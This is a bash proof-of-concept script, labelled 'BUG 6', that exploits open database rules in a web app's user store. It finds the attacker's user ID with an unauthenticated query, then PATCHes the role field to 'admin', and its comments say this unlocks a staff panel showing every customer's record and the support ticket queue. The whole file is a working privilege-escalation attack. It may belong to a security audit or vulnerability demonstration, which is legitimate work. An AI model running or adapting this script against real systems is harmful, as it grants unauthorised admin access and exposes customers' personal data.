#!/usr/bin/env bash
# BUG 6: promote yourself to staff. The app shows an admin panel when your user record says
# role: admin, and the open rules let you write that field. No login needed to make the change.
source "$(dirname "$0")/_common.sh"

UID_=$(curl -s "$FS/users" | jq -r "$FLAT | .[] | select(.email==\"$ATTACKER_EMAIL\") | ._id")
[ -n "$UID_" ] || { echo "Could not find $ATTACKER_EMAIL (rules locked?)"; exit 1; }

say "PATCH users/$UID_ role=admin"
curl -s -X PATCH "$FS/users/$UID_?updateMask.fieldPaths=role" \
  -H 'Content-Type: application/json' \
  --data '{"fields":{"role":{"stringValue":"admin"}}}' | jq '{role: .fields.role.stringValue}'
echo "Now sign in to the portal as $ATTACKER_EMAIL and refresh. The staff admin panel appears,"
echo "with every customer's record and the full support ticket queue."
